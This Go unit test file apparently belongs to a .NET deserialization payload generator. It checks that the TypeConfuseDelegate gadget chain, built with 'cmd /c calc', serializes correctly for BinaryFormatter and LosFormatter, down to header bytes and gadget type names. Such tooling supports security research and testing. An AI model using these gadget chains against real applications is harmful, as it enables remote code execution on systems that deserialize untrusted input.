package gadget_test

import (
	"bytes"
	"encoding/base64"
	"strings"
	"testing"

	"g0serial/internal/formatter"
	"g0serial/internal/gadget"
	"g0serial/internal/spec"
)

func buildTCD(t *testing.T, formatterName, command string) []byte {
	t.Helper()
	g, err := gadget.MustGet("TypeConfuseDelegate")
	if err != nil {
		t.Fatal(err)
	}
	node, err := g.Build(formatterName, spec.SplitCommand(command, false), spec.Options{})
	if err != nil {
		t.Fatal(err)
	}
	f, err := formatter.MustGet(formatterName)
	if err != nil {
		t.Fatal(err)
	}
	out, err := f.Serialize(node, spec.Options{})
	if err != nil {
		t.Fatal(err)
	}
	return out
}

func TestTypeConfuseDelegateBinaryFormatter(t *testing.T) {
	raw := buildTCD(t, "BinaryFormatter", "cmd /c calc")
	if len(raw) < 100 {
		t.Fatalf("stream demasiado corto: %d bytes", len(raw))
	}
	// cabecera
	wantHeader := []byte{0, 1, 0, 0, 0, 0xff, 0xff, 0xff, 0xff, 1, 0, 0, 0, 0, 0, 0, 0, 0x0c, 2, 0, 0, 0}
	if !bytes.HasPrefix(raw, wantHeader) {
		t.Errorf("cabecera incorrecta: %x", raw[:len(wantHeader)])
	}
	if raw[len(raw)-1] != 0x0b {
		t.Errorf("falta MessageEnd: %x", raw[len(raw)-1])
	}
	for _, s := range []string{"SortedSet`1", "DelegateSerializationHolder", "System.Diagnostics.Process", "Start"} {
		if !bytes.Contains(raw, []byte(s)) {
			t.Errorf("falta %q en el stream", s)
		}
	}
	if !bytes.Contains(raw, []byte("/c calc")) {
		t.Error("el comando no aparece en el stream")
	}
}

func TestTypeConfuseDelegateLosFormatter(t *testing.T) {
	out := buildTCD(t, "LosFormatter", "cmd /c calc")
	if !bytes.HasPrefix(out, []byte("/wEy")) {
		t.Errorf("LosFormatter debería empezar por /wEy: %s", out[:8])
	}
	stream, err := base64.StdEncoding.DecodeString(strings.TrimSpace(string(out)))
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.HasPrefix(stream, []byte{0xff, 0x01, 0x32}) {
		t.Errorf("envoltura incorrecta: %x", stream[:3])
	}
}
